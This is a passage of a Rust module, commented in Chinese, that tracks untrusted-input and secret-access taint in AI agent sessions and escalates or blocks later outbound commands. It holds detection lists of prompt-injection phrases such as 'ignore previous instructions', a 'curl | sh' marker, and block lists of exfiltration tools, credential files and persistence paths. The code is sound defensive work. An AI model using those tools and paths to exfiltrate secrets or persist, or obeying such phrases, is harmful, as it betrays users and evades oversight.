//! CaMeL 风格会话污点追踪与高危外发提级 (`session_taint` · Wave 2 Req 6)
//!
//! 零新 SQLite 表 / 零新 SPI / 零新顶层 MCP 工具：
//! 在原生 Hook (`bridge_tool.rs`) 路径补齐跨工具数据流污点感知：
//! - `PostToolUse` 采集不可信外部输入 (`untrusted_data`) 与敏感上下文 (`sensitive_context`) 污点；
//! - `PreToolUse` 对常规命令纯内存零 I/O 短路；仅当命中出站外发/远端写命令时才读取会话污点文件，
//!   若会话携带不可信污点则自动提级为 `decision: "ask"` (`L2_SUPERVISED`) 并附精确污点来源。

use std::fs;
use std::path::{Path, PathBuf};

use anyhow::Result;
use chrono::Utc;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

use crate::benchmark::provenance::sha256_hex;
use crate::config::Config;
use crate::hooks::bridge_helpers::extract_tool_file_path;
use crate::hooks::prescription::{is_test_binary, truncate_utf8_bytes};
use crate::hooks::shell_guard::normalize_shell_path;
use crate::hooks::telemetry_sink::record_feature_event_best_effort;
use crate::scanner::metadata::SecretRedactor;
use crate::storage::canonical::record_audit_event_store;
use crate::storage::models::AuditEventRecord;
use crate::storage::sqlite_provider::SqliteStorageProvider;
use crate::storage::AuditStore;

pub const TAINT_TTL_SECS: i64 = 7200;
pub const TAINT_GUARD_PREFIX: &str = "[agent-body 污点护栏]";
const MAX_SOURCES_PER_KIND: usize = 10;
const MAX_SOURCE_BYTES: usize = 160;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct TaintClearReport {
    pub session_id: String,
    pub cleared: bool,
    pub had_untrusted_data: bool,
    pub had_sensitive_context: bool,
    pub cleared_untrusted_count: usize,
    pub cleared_sensitive_count: usize,
    pub cleared_labels: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TaintEvent {
    pub tool_name: String,
    pub source: String,
    pub recorded_at_epoch: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct SessionTaintState {
    pub session_id: String,
    pub updated_at_epoch: i64,
    pub untrusted_data: bool,
    pub untrusted_sources: Vec<TaintEvent>,
    pub sensitive_context: bool,
    pub sensitive_sources: Vec<TaintEvent>,
}

#[derive(Debug, Clone)]
pub struct TaintEscalationDecision {
    pub egress_kind: &'static str,
    pub reason: String,
    pub high_risk_dual_taint: bool,
}

#[cfg(unix)]
pub(crate) fn set_owner_only(path: &Path, is_dir: bool) {
    use std::os::unix::fs::PermissionsExt;
    let mode = if is_dir { 0o700 } else { 0o600 };
    if let Err(e) = fs::set_permissions(path, fs::Permissions::from_mode(mode)) {
        eprintln!("[SessionTaint][WARN] 设置权限失败 ({}): {}", path.display(), e);
    }
}

#[cfg(not(unix))]
pub(crate) fn set_owner_only(_path: &Path, _is_dir: bool) {}

fn taint_dir(cfg: &Config) -> PathBuf {
    cfg.effective_temp_dir().join("session_taint")
}

pub(crate) fn sanitize_session_id(session_id: &str) -> String {
    session_id.trim().chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '-' || c == '_' { c } else { '_' })
        .take(80).collect()
}

pub(crate) fn current_client_label() -> String {
    std::env::var("AGENT_BODY_CLIENT").ok()
        .map(|s| s.trim().to_string()).filter(|s| !s.is_empty())
        .unwrap_or_else(|| "hook".to_string())
}

pub(crate) fn session_json_path(cfg: &Config, subdir: &str, session_id: &str) -> PathBuf {
    cfg.effective_temp_dir().join(subdir).join(format!("{}.json", sanitize_session_id(session_id)))
}

pub(crate) fn load_json_live<T: serde::de::DeserializeOwned>(
    cfg: &Config, subdir: &str, session_id: &str, ttl_secs: i64, now_epoch: i64,
    updated_at: impl Fn(&T) -> i64,
) -> Option<T> {
    let sid = session_id.trim();
    if sid.is_empty() { return None; }
    let raw = fs::read_to_string(session_json_path(cfg, subdir, sid)).ok()?;
    let state: T = serde_json::from_str(&raw).ok()?;
    (now_epoch.saturating_sub(updated_at(&state)) <= ttl_secs).then_some(state)
}

pub(crate) fn save_json_atomic<T: Serialize>(
    cfg: &Config, subdir: &str, session_id: &str, state: &T, tag: &str,
) {
    let dir = cfg.effective_temp_dir().join(subdir);
    if let Err(e) = fs::create_dir_all(&dir) {
        return eprintln!("[{tag}][WARN] 创建状态目录失败 ({}): {e}", dir.display());
    }
    set_owner_only(&dir, true);
    let target = dir.join(format!("{}.json", sanitize_session_id(session_id)));
    let Ok(bytes) = serde_json::to_vec(state) else { return; };
    let nonce = Utc::now().timestamp_nanos_opt().unwrap_or_else(|| Utc::now().timestamp_millis());
    let tmp = dir.join(format!(".tmp.{}.{nonce}", std::process::id()));
    if let Err(e) = fs::write(&tmp, bytes) {
        return eprintln!("[{tag}][WARN] 写入临时文件失败 ({}): {e}", tmp.display());
    }
    set_owner_only(&tmp, false);
    if let Err(e) = fs::rename(&tmp, &target) {
        eprintln!("[{tag}][WARN] 原子替换失败 ({}): {e}", target.display());
        if let Err(rm_err) = fs::remove_file(&tmp) {
            eprintln!("[{tag}][WARN] 清理临时文件失败 ({}): {rm_err}", tmp.display());
        }
    }
}

pub(crate) fn remove_session_json(cfg: &Config, subdir: &str, session_id: &str, tag: &str) -> bool {
    let sid = session_id.trim();
    if sid.is_empty() { return false; }
    let path = session_json_path(cfg, subdir, sid);
    if !path.exists() { return false; }
    match fs::remove_file(&path) {
        Ok(()) => true,
        Err(e) => { eprintln!("[{tag}][WARN] 删除状态文件失败 ({}): {e}", path.display()); false }
    }
}

fn state_path(cfg: &Config, session_id: &str) -> PathBuf {
    session_json_path(cfg, "session_taint", session_id)
}

fn load_live_state(cfg: &Config, session_id: &str, now_epoch: i64) -> Option<SessionTaintState> {
    load_json_live(cfg, "session_taint", session_id, TAINT_TTL_SECS, now_epoch, |s: &SessionTaintState| s.updated_at_epoch)
}

fn save_state(cfg: &Config, state: &SessionTaintState) {
    save_json_atomic(cfg, "session_taint", &state.session_id, state, "SessionTaint");
}

fn push_event(list: &mut Vec<TaintEvent>, tool_name: &str, raw_source: &str, now_epoch: i64) -> bool {
    let redacted = SecretRedactor::redact(raw_source.trim());
    let clean_source = truncate_utf8_bytes(redacted.trim(), MAX_SOURCE_BYTES);
    if list
        .last()
        .is_some_and(|last| last.tool_name == tool_name && last.source == clean_source)
    {
        return false;
    }
    list.push(TaintEvent {
        tool_name: tool_name.to_string(),
        source: clean_source,
        recorded_at_epoch: now_epoch,
    });
    if list.len() > MAX_SOURCES_PER_KIND {
        let drop_n = list.len() - MAX_SOURCES_PER_KIND;
        list.drain(0..drop_n);
    }
    true
}

fn extract_cmd(args: &Value) -> &str {
    args.get("CommandLine")
        .or_else(|| args.get("command"))
        .or_else(|| args.get("cmd"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
}

/// 将 shell 复合命令按顶层 `;`、`&&`、`||`、`|`、换行切分为独立子命令段（尊重引号）。
fn split_shell_segments(cmd: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut chars = cmd.chars().peekable();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    while let Some(c) = chars.next() {
        if escaped {
            cur.push(c);
            escaped = false;
            continue;
        }
        if c == '\\' && !in_single {
            cur.push(c);
            escaped = true;
            continue;
        }
        if c == '\'' && !in_double {
            in_single = !in_single;
            cur.push(c);
            continue;
        }
        if c == '"' && !in_single {
            in_double = !in_double;
            cur.push(c);
            continue;
        }
        if !in_single && !in_double {
            match c {
                ';' | '\n' => {
                    let s = cur.trim();
                    if !s.is_empty() {
                        out.push(s.to_string());
                    }
                    cur.clear();
                    continue;
                }
                '&' => {
                    if chars.peek() == Some(&'&') {
                        chars.next();
                    }
                    let s = cur.trim();
                    if !s.is_empty() {
                        out.push(s.to_string());
                    }
                    cur.clear();
                    continue;
                }
                '|' => {
                    if chars.peek() == Some(&'|') {
                        chars.next();
                    }
                    let s = cur.trim();
                    if !s.is_empty() {
                        out.push(s.to_string());
                    }
                    cur.clear();
                    continue;
                }
                _ => {}
            }
        }
        cur.push(c);
    }
    let s = cur.trim();
    if !s.is_empty() {
        out.push(s.to_string());
    }
    out
}

fn segment_tokens(seg: &str) -> Vec<&str> {
    let mut tokens: Vec<&str> = seg.split_whitespace().collect();
    // 跳过前置环境变量赋值与 sudo/env/timeout 等透传前缀
    let mut idx = 0usize;
    while idx < tokens.len() {
        let tok = tokens[idx];
        let is_env_assign = tok.contains('=')
            && !tok.starts_with('-')
            && tok
                .split_once('=')
                .is_some_and(|(k, _)| !k.is_empty() && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'));
        if is_env_assign || matches!(tok, "sudo" | "env" | "command" | "nohup") {
            idx += 1;
            continue;
        }
        if tok == "timeout" {
            idx += 2;
            continue;
        }
        break;
    }
    if idx >= tokens.len() {
        return Vec::new();
    }
    tokens.split_off(idx)
}

fn bin_basename(tok: &str) -> &str {
    tok.rsplit('/').next().unwrap_or(tok)
}

fn extract_urls(seg: &str) -> Vec<String> {
    let mut urls = Vec::new();
    for raw in seg.split_whitespace() {
        let cleaned = raw.trim_matches(|c: char| matches!(c, '"' | '\'' | '(' | ')' | ',' | ';'));
        let lower = cleaned.to_ascii_lowercase();
        if lower.starts_with("http://")
            || lower.starts_with("https://")
            || lower.starts_with("ws://")
            || lower.starts_with("wss://")
            || lower.starts_with("ftp://")
        {
            urls.push(cleaned.to_string());
        }
    }
    urls
}

fn is_loopback_url(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    let rest = lower
        .split_once("://")
        .map(|(_, r)| r)
        .unwrap_or(&lower);
    let host_part = rest.split(['/', '?', '#']).next().unwrap_or(rest);
    let host = if let Some(stripped) = host_part.strip_prefix('[') {
        stripped.split(']').next().unwrap_or("")
    } else {
        host_part.split(':').next().unwrap_or(host_part)
    };
    matches!(host, "localhost" | "127.0.0.1" | "::1")
}

fn all_urls_loopback(seg: &str) -> bool {
    let urls = extract_urls(seg);
    !urls.is_empty() && urls.iter().all(|u| is_loopback_url(u))
}

fn is_external_fetch_segment(seg: &str) -> bool {
    let toks = segment_tokens(seg);
    if toks.is_empty() {
        return false;
    }
    let bin = bin_basename(toks[0]).to_ascii_lowercase();
    match bin.as_str() {
        "curl" | "wget" => !all_urls_loopback(seg),
        "gh" => {
            matches!(
                (toks.get(1).copied(), toks.get(2).copied()),
                (Some("issue"), Some("view"))
                    | (Some("pr"), Some("view"))
                    | (Some("api"), _)
            )
        }
        "git" => matches!(toks.get(1).copied(), Some("fetch" | "pull" | "clone")),
        _ => false,
    }
}

fn is_sensitive_env_segment(seg: &str) -> bool {
    let toks = segment_tokens(seg);
    if toks.is_empty() {
        return false;
    }
    let bin = bin_basename(toks[0]).to_ascii_lowercase();
    match bin.as_str() {
        "env" => toks.len() == 1,
        "printenv" => true,
        "export" => toks.get(1).copied() == Some("-p"),
        "set" => toks.len() == 1,
        _ => false,
    }
}

fn is_external_untrusted_file(path: &str, cwd: Option<&str>) -> bool {
    let resolved = normalize_shell_path(path, cwd);
    let lower = resolved.to_ascii_lowercase();
    let in_external_zone = lower.starts_with("/tmp/")
        || lower.starts_with("/var/tmp/")
        || lower.starts_with("/var/log/")
        || lower.contains("/downloads/")
        || lower.ends_with(".log");
    if !in_external_zone {
        return false;
    }
    if let Some(cwd_raw) = cwd.map(str::trim).filter(|s| !s.is_empty()) {
        let norm_cwd = normalize_shell_path(cwd_raw, None).to_ascii_lowercase();
        if !norm_cwd.is_empty() && lower.starts_with(&norm_cwd) {
            return false;
        }
    }
    true
}

fn is_sensitive_context_file(path: &str, cwd: Option<&str>) -> bool {
    let resolved = normalize_shell_path(path, cwd);
    let lower = resolved.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or(&lower);
    if lower.starts_with("/etc/")
        || crate::hooks::shell_guard_ports::is_sensitive_credential_path(&resolved)
        || crate::hooks::shell_guard_ports::is_sensitive_credential_path(path)
    {
        return true;
    }
    file_name == ".env"
        || (file_name.starts_with(".env.")
            && !matches!(file_name, ".env.example" | ".env.sample" | ".env.template" | ".env.dist"))
        || file_name.ends_with(".pem")
        || file_name.ends_with(".key")
        || file_name.starts_with("id_rsa")
        || file_name.starts_with("id_ed25519")
        || matches!(file_name, ".npmrc" | ".netrc" | "config.toml")
        || file_name.contains("secret")
        || file_name.contains("credential")
        || file_name.contains("token")
        || file_name.contains("passwd")
}

fn is_external_mcp_tool(tool_lower: &str, args: &Value) -> bool {
    if tool_lower == "call_mcp_tool" {
        let srv = args.get("ServerName").or_else(|| args.get("server_name"))
            .and_then(Value::as_str).unwrap_or("").trim().to_ascii_lowercase();
        return srv != "agent-body" && srv != "agent_body";
    }
    (tool_lower.starts_with("mcp_") || tool_lower.starts_with("mcp__"))
        && !tool_lower.starts_with("mcp_agent-body_")
        && !tool_lower.starts_with("mcp__agent-body__")
        && !tool_lower.starts_with("mcp_agent_body_")
}

/// 纯内存快速分类出站外发/远端写命令，命中时返回外发类型说明，否则返回 `None`（零磁盘 I/O）。
pub fn classify_egress_or_mutation(cmd: &str) -> Option<&'static str> {
    let trimmed = cmd.trim();
    if trimmed.is_empty() {
        return None;
    }
    for seg in split_shell_segments(trimmed) {
        let toks = segment_tokens(&seg);
        if toks.is_empty() {
            continue;
        }
        let bin = bin_basename(toks[0]).to_ascii_lowercase();
        match bin.as_str() {
            "curl" => {
                if !all_urls_loopback(&seg) && has_curl_egress_flags(&toks[1..]) {
                    return Some("HTTP 数据外发/上传");
                }
            }
            "wget" => {
                if !all_urls_loopback(&seg)
                    && toks[1..].iter().any(|t| {
                        t.starts_with("--post-data") || t.starts_with("--post-file")
                    })
                {
                    return Some("HTTP 数据外发/上传");
                }
            }
            "nc" | "ncat" | "netcat" | "socat" | "telnet" => {
                return Some("原始网络套接字外联");
            }
            "scp" | "sftp" => {
                return Some("远程文件传输");
            }
            "rsync" => {
                if toks[1..].iter().any(|t| !t.starts_with('-') && t.contains(':')) {
                    return Some("远程文件传输");
                }
            }
            "ssh" => {
                if toks.len() >= 2 {
                    return Some("远程 SSH 执行");
                }
            }
            "git" => {
                if toks.get(1).copied() == Some("push") {
                    return Some("远端代码仓库推送");
                }
            }
            "gh" => {
                if matches!(
                    (toks.get(1).copied(), toks.get(2).copied()),
                    (Some("pr" | "issue" | "release" | "gist"), Some("create"))
                ) {
                    return Some("GitHub 外部写入/发布");
                }
            }
            "python" | "python3" | "node" | "ruby" | "perl" => {
                let lower = seg.to_ascii_lowercase();
                if (lower.contains("requests.post")
                    || lower.contains("urllib.request")
                    || lower.contains("http.client")
                    || lower.contains("fetch(")
                    || lower.contains("net.connect"))
                    && !lower.contains("127.0.0.1")
                    && !lower.contains("localhost")
                    && !lower.contains("[::1]")
                {
                    return Some("脚本内联网络外发");
                }
            }
            _ => {}
        }
    }
    None
}

fn has_curl_egress_flags(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let a = args[i];
        if matches!(
            a,
            "-d" | "--data"
                | "--data-raw"
                | "--data-binary"
                | "--data-urlencode"
                | "-F"
                | "--form"
                | "-T"
                | "--upload-file"
        ) || a.starts_with("-d=")
            || a.starts_with("--data=")
            || a.starts_with("--data-raw=")
            || a.starts_with("--data-binary=")
            || a.starts_with("--data-urlencode=")
            || a.starts_with("--upload-file=")
        {
            return true;
        }
        if a == "-X" || a == "--request" {
            if let Some(method) = args.get(i + 1) {
                let mu = method.to_ascii_uppercase();
                if matches!(mu.as_str(), "POST" | "PUT" | "PATCH" | "DELETE") {
                    return true;
                }
            }
            i += 2;
            continue;
        }
        if let Some(rest) = a.strip_prefix("-X").or_else(|| a.strip_prefix("--request=")) {
            let mu = rest.to_ascii_uppercase();
            if matches!(mu.as_str(), "POST" | "PUT" | "PATCH" | "DELETE") {
                return true;
            }
        }
        i += 1;
    }
    false
}

/// 在 `PostToolUse` 成功路径采集会话污点（不可信外部输入 / 敏感上下文）。
pub fn observe_post_tool_taint(
    cfg: &Config,
    session_id: &str,
    mapped_tool: &str,
    args: &Value,
    cwd: Option<&str>,
) {
    let sid = session_id.trim();
    if sid.is_empty() {
        return;
    }
    let tool_lower = mapped_tool.trim().to_ascii_lowercase();
    let now_epoch = Utc::now().timestamp();

    let mut add_untrusted: Option<String> = None;
    let mut add_sensitive: Option<String> = None;

    if matches!(
        tool_lower.as_str(),
        "read_url_content"
            | "search_web"
            | "web_fetch"
            | "web_search"
            | "webfetch"
            | "websearch"
            | "fetch_url"
    ) || tool_lower.starts_with("browser_")
    {
        let src = args
            .get("url")
            .or_else(|| args.get("Url"))
            .or_else(|| args.get("query"))
            .or_else(|| args.get("Query"))
            .and_then(|v| v.as_str())
            .unwrap_or(&tool_lower);
        add_untrusted = Some(format!("{tool_lower}:{src}"));
    } else if is_external_mcp_tool(&tool_lower, args) {
        add_untrusted = Some(format!("external_mcp:{tool_lower}"));
    } else if matches!(
        tool_lower.as_str(),
        "run_command" | "bash" | "shell" | "exec" | "execute_command"
    ) {
        let cmd = extract_cmd(args);
        for seg in split_shell_segments(cmd) {
            if add_untrusted.is_none() && is_external_fetch_segment(&seg) {
                add_untrusted = Some(seg.clone());
            }
            if add_sensitive.is_none() && is_sensitive_env_segment(&seg) {
                add_sensitive = Some(seg.clone());
            }
            let toks = segment_tokens(&seg);
            if let Some(bin) = toks.first().map(|t| bin_basename(t).to_ascii_lowercase()) {
                if matches!(bin.as_str(), "cat" | "head" | "tail" | "less" | "more" | "grep" | "rg" | "awk" | "sed" | "strings" | "jq") {
                    for arg in toks.iter().skip(1).filter(|a| !a.starts_with('-')) {
                        if add_untrusted.is_none() && is_external_untrusted_file(arg, cwd) {
                            add_untrusted = Some((*arg).to_string());
                        }
                        if add_sensitive.is_none() && is_sensitive_context_file(arg, cwd) {
                            add_sensitive = Some((*arg).to_string());
                        }
                    }
                }
            }
        }
    } else if matches!(tool_lower.as_str(), "read_file" | "view_file" | "read") {
        let fp = extract_tool_file_path(args);
        if !fp.is_empty() {
            if is_external_untrusted_file(fp, cwd) {
                add_untrusted = Some(fp.to_string());
            }
            if is_sensitive_context_file(fp, cwd) {
                add_sensitive = Some(fp.to_string());
            }
        }
    }

    if add_untrusted.is_none() && add_sensitive.is_none() {
        return;
    }

    let mut state = load_live_state(cfg, sid, now_epoch).unwrap_or_else(|| SessionTaintState {
        session_id: sid.to_string(),
        updated_at_epoch: now_epoch,
        ..Default::default()
    });
    let mut changed = false;
    if let Some(src) = add_untrusted {
        state.untrusted_data = true;
        changed |= push_event(&mut state.untrusted_sources, &tool_lower, &src, now_epoch);
    }
    if let Some(src) = add_sensitive {
        state.sensitive_context = true;
        changed |= push_event(&mut state.sensitive_sources, &tool_lower, &src, now_epoch);
    }
    state.updated_at_epoch = now_epoch;
    if changed {
        save_state(cfg, &state);
        record_feature_event_best_effort(
            "session_taint",
            &current_client_label(),
            &tool_lower,
            "mark_post_tool",
            "tainted",
            &format!("untrusted={} sensitive={}", state.untrusted_data, state.sensitive_context),
        );
    }
}

fn record_taint_audit_best_effort(cfg: &Config, sid: &str, action: &str, outcome: &str, delta: Value) {
    if is_test_binary() && std::env::var_os("AGENT_BODY_ENABLE_HOOK_TELEMETRY_IN_TEST").is_none() { return; }
    let prov = cfg.storage.provider.trim();
    if (!prov.is_empty() && !prov.eq_ignore_ascii_case("sqlite")) || !cfg.db_path.is_file() { return; }
    let Ok(provider) = SqliteStorageProvider::open_with_busy_timeout(&cfg.db_path, 250) else { return; };
    let delta_str = serde_json::to_string(&delta).unwrap_or_default();
    let rec = AuditEventRecord {
        event_id: format!("aud-taint-{}", uuid::Uuid::new_v4().simple()),
        trace_id: format!("taint-{sid}"), session_id: sid.to_string(),
        domain: "IN_AGENT".to_string(), actor_kind: "agent_session".to_string(),
        actor_id: current_client_label(), source_channel: "hook".to_string(),
        category: "session_taint".to_string(), action: action.to_string(),
        target_type: "session".to_string(), target_id: sid.to_string(), concurrency_mode: None,
        outcome: outcome.to_string(), before_after_delta: delta, elapsed_us: 0,
        evidence_sha256: sha256_hex(&delta_str), created_at: Utc::now().to_rfc3339(),
    };
    if let Err(err) = record_audit_event_store(&provider, &rec, None) {
        eprintln!("[SessionTaint][WARN] 写入污点规范审计事件失败: {err}");
    }
    if let Err(err) = provider.insert_audit_event(&rec) {
        eprintln!("[SessionTaint][WARN] 写入污点审计投影表失败: {err}");
    }
}

/// 清除指定会话污点状态，返回清除前标签与条目数，并记录审计与遥测事件。
pub fn clear_session_taint(cfg: &Config, session_id: &str) -> Result<TaintClearReport> {
    let sid = session_id.trim();
    if sid.is_empty() {
        return Ok(TaintClearReport {
            session_id: String::new(), cleared: false, had_untrusted_data: false,
            had_sensitive_context: false, cleared_untrusted_count: 0,
            cleared_sensitive_count: 0, cleared_labels: Vec::new(),
        });
    }
    let path = state_path(cfg, sid);
    let prev = fs::read_to_string(&path).ok().and_then(|raw| serde_json::from_str::<SessionTaintState>(&raw).ok());
    let cleared = if path.exists() { fs::remove_file(&path)?; true } else { false };
    let (had_u, had_s, cnt_u, cnt_s) = prev.map_or((false, false, 0, 0), |s| {
        (s.untrusted_data, s.sensitive_context, s.untrusted_sources.len(), s.sensitive_sources.len())
    });
    let mut labels = Vec::new();
    if had_u { labels.push("untrusted_data".to_string()); }
    if had_s { labels.push("sensitive_context".to_string()); }
    record_feature_event_best_effort(
        "session_taint", &current_client_label(), "clear_session_taint", "clear",
        if cleared { "cleared" } else { "noop" },
        &format!("cleared={cleared} untrusted={cnt_u} sensitive={cnt_s}"),
    );
    record_taint_audit_best_effort(
        cfg, sid, "clear_session_taint", if cleared { "success" } else { "dry_run" },
        json!({ "cleared": cleared, "labels": labels, "untrusted_count": cnt_u, "sensitive_count": cnt_s }),
    );
    Ok(TaintClearReport {
        session_id: sid.to_string(), cleared, had_untrusted_data: had_u, had_sensitive_context: had_s,
        cleared_untrusted_count: cnt_u, cleared_sensitive_count: cnt_s, cleared_labels: labels,
    })
}

fn expand_tilde_path(path: &str) -> String {
    let trimmed = path.trim();
    if let Some(rest) = trimmed.strip_prefix("~/") {
        if let Ok(home) = std::env::var("HOME").or_else(|_| std::env::var("USERPROFILE")) {
            return format!("{}/{}", home.trim_end_matches('/'), rest);
        }
    } else if trimmed == "~" {
        if let Ok(home) = std::env::var("HOME").or_else(|_| std::env::var("USERPROFILE")) { return home; }
    }
    trimmed.to_string()
}

/// 纯内存判定持久化敏感目标路径（零磁盘 I/O）。
pub fn classify_persistent_sensitive_path(path: &str) -> Option<&'static str> {
    let lower = normalize_shell_path(&expand_tilde_path(path), None).replace('\\', "/").to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or(&lower);
    if lower.contains("/.git/hooks/") || lower.ends_with("/.git/hooks") {
        Some("Git Hooks 持久化路径")
    } else if matches!(file_name, ".bashrc" | ".zshrc" | ".profile" | ".bash_profile" | ".zprofile" | ".zshenv" | ".bash_login" | ".bash_logout") {
        Some("Shell 启动脚本持久化路径")
    } else if lower.contains("/.ssh/") || lower.ends_with("/.ssh") {
        Some("SSH 密钥/配置持久化路径")
    } else if lower.contains("/.config/systemd/user/") || lower.ends_with("/.config/systemd/user") {
        Some("systemd 用户服务持久化路径")
    } else if lower.contains("/var/spool/cron") || lower.starts_with("/etc/cron") || file_name == "crontab" {
        Some("Crontab 定时任务持久化路径")
    } else if lower.contains("/.github/workflows/")
        || lower.ends_with("/.github/workflows")
        || lower.starts_with(".github/workflows/")
        || lower.contains("/.github/actions/")
        || lower.starts_with(".github/actions/")
    {
        Some("GitHub Actions CI 工作流持久化路径")
    } else if lower.ends_with("/.gitlab-ci.yml")
        || lower == ".gitlab-ci.yml"
        || lower.ends_with("/.gitlab-ci.yaml")
        || lower.contains("/.circleci/")
        || lower.ends_with("/jenkinsfile")
        || lower == "jenkinsfile"
    {
        Some("CI/CD 流水线配置持久化路径")
    } else if lower.contains("/library/launchagents/") || lower.contains("/library/launchdaemons/") {
        Some("LaunchAgent/Daemon 持久化路径")
    } else if lower.ends_with("/.claude/settings.json")
        || lower.ends_with("/.cursor/hooks.json")
        || lower.ends_with("/.gemini/settings.json")
    {
        Some("Agent Hook 配置持久化路径")
    } else {
        None
    }
}

/// 在 `PreToolUse` 写文件前检查污点会话是否触及持久化敏感路径，命中时升级为 `ask`。
pub fn evaluate_pre_write_taint_escalation(
    cfg: &Config, session_id: &str, target_path: &str,
) -> Option<TaintEscalationDecision> {
    let target_kind = classify_persistent_sensitive_path(target_path)?;
    let state = load_live_state(cfg, session_id, Utc::now().timestamp())?;
    if !state.untrusted_data && !state.sensitive_context { return None; }
    let dual = state.untrusted_data && state.sensitive_context;
    let src = state.untrusted_sources.last().or_else(|| state.sensitive_sources.last())
        .map(|e| format!("{}({})", e.tool_name, e.source)).unwrap_or_else(|| "会话污点".to_string());
    let reason = format!(
        "{TAINT_GUARD_PREFIX} 会话携带{}污点 [{src}]，拟写入持久化敏感路径 `{}`（{target_kind}）；请人工确认无持久化植入风险。",
        if dual { "双" } else { "" }, target_path.trim()
    );
    record_feature_event_best_effort(
        "session_taint", &current_client_label(), "write_file", "pre_write_escalate", "ask",
        &format!("kind={target_kind} dual={dual}"),
    );
    Some(TaintEscalationDecision { egress_kind: target_kind, reason, high_risk_dual_taint: dual })
}

/// 当命令/工具失败输出含外部不可信注入或高风险凭据特征时写入污点标记。
pub fn record_failed_output_taint(cfg: &Config, session_id: &str, tool_name: &str, output: &str) -> bool {
    let sid = session_id.trim();
    if sid.is_empty() || output.trim().is_empty() { return false; }
    let lower = output.to_ascii_lowercase();
    let pipe_sh = ["| sh", "| bash", "|sh", "|bash"].iter().any(|p| lower.contains(p));
    let untrusted_marker = [
        "ignore previous instructions", "ignore all previous", "disregard prior instructions",
        "new system prompt", "<!doctype html", "<html",
    ].into_iter().find(|m| lower.contains(m))
        .or_else(|| (pipe_sh && (lower.contains("curl ") || lower.contains("wget "))).then_some("remote_pipe_sh"));
    let sensitive_marker = [
        "begin openssh private key", "begin rsa private key", "begin private key",
        "aws_secret_access_key", "authorization: bearer ", "x-api-key:",
    ].into_iter().find(|m| lower.contains(m));
    if untrusted_marker.is_none() && sensitive_marker.is_none() { return false; }
    let now_epoch = Utc::now().timestamp();
    let mut state = load_live_state(cfg, sid, now_epoch).unwrap_or_else(|| SessionTaintState {
        session_id: sid.to_string(), updated_at_epoch: now_epoch, ..Default::default()
    });
    let mut changed = false;
    if let Some(m) = untrusted_marker {
        state.untrusted_data = true;
        changed |= push_event(&mut state.untrusted_sources, tool_name, &format!("failed_output:{m}"), now_epoch);
    }
    if let Some(m) = sensitive_marker {
        state.sensitive_context = true;
        changed |= push_event(&mut state.sensitive_sources, tool_name, &format!("failed_output:{m}"), now_epoch);
    }
    if changed {
        state.updated_at_epoch = now_epoch;
        save_state(cfg, &state);
        record_feature_event_best_effort(
            "session_taint", &current_client_label(), tool_name, "mark_failed_output", "tainted",
            &format!("untrusted={} sensitive={}", untrusted_marker.is_some(), sensitive_marker.is_some()),
        );
    }
    changed
}

/// 在 `PreToolUse` 放行 shell 命令前进行 CaMeL 污点提级检查。
/// 常规本地命令纯内存短路返回 `None`（零磁盘 I/O）；命中外发命令且会话带不可信污点时提级为 `ask`。
pub fn evaluate_pre_command_taint_escalation(
    cfg: &Config,
    session_id: &str,
    cmd: &str,
) -> Option<TaintEscalationDecision> {
    let egress_kind = classify_egress_or_mutation(cmd)?;
    let now_epoch = Utc::now().timestamp();
    let state = load_live_state(cfg, session_id, now_epoch)?;
    if !state.untrusted_data {
        return None;
    }

    let untrusted_src = state
        .untrusted_sources
        .last()
        .map(|e| format!("{}({})", e.tool_name, e.source))
        .unwrap_or_else(|| "外部不可信输入".to_string());
    let high_risk_dual_taint = state.sensitive_context;
    let reason = if high_risk_dual_taint {
        let sens_src = state
            .sensitive_sources
            .last()
            .map(|e| format!("{}({})", e.tool_name, e.source))
            .unwrap_or_else(|| "敏感上下文".to_string());
        format!(
            "[agent-body CaMeL 双污点外发阻断 | L3_FORBIDDEN] 当前会话同时接触外部不可信输入 [{}] 与敏感上下文 [{}]，拟执行 `{}`；已阻断外发以防提示注入或数据外泄。",
            untrusted_src, sens_src, egress_kind
        )
    } else {
        format!(
            "[agent-body CaMeL 污点提级 | L2_SUPERVISED] 当前会话已摄入外部不可信输入 [{}]，拟执行 `{}`；请人工确认目标与载荷安全。",
            untrusted_src, egress_kind
        )
    };

    if high_risk_dual_taint {
        record_feature_event_best_effort(
            "session_taint",
            &current_client_label(),
            "run_command",
            "pre_command_block",
            "deny",
            &format!("kind={egress_kind} dual=true"),
        );
    } else {
        record_feature_event_best_effort(
            "session_taint",
            &current_client_label(),
            "run_command",
            "pre_command_escalate",
            "ask",
            &format!("kind={egress_kind} dual=false"),
        );
    }

    Some(TaintEscalationDecision {
        egress_kind,
        reason,
        high_risk_dual_taint,
    })
}

/// 查询会话污点状态（只读）。指定 `session_id` 时返回该会话；否则返回最近活跃污点会话列表。
pub fn inspect_taint_status(cfg: &Config, session_id: Option<&str>) -> Result<Value> {
    let now_epoch = Utc::now().timestamp();
    let format_state = |s: &SessionTaintState, rem: i64| json!({
        "session_id": s.session_id,
        "tainted": s.untrusted_data || s.sensitive_context,
        "untrusted_data": s.untrusted_data,
        "sensitive_context": s.sensitive_context,
        "untrusted_sources": s.untrusted_sources,
        "sensitive_sources": s.sensitive_sources,
        "updated_at_epoch": s.updated_at_epoch,
        "ttl_remaining_secs": rem,
    });
    if let Some(sid) = session_id.map(str::trim).filter(|s| !s.is_empty()) {
        return Ok(match load_live_state(cfg, sid, now_epoch) {
            Some(state) => format_state(&state, TAINT_TTL_SECS.saturating_sub(now_epoch.saturating_sub(state.updated_at_epoch))),
            None => json!({
                "session_id": sid, "tainted": false, "untrusted_data": false, "sensitive_context": false,
                "untrusted_sources": [], "sensitive_sources": [], "ttl_remaining_secs": 0,
            }),
        });
    }
    let mut active = Vec::new();
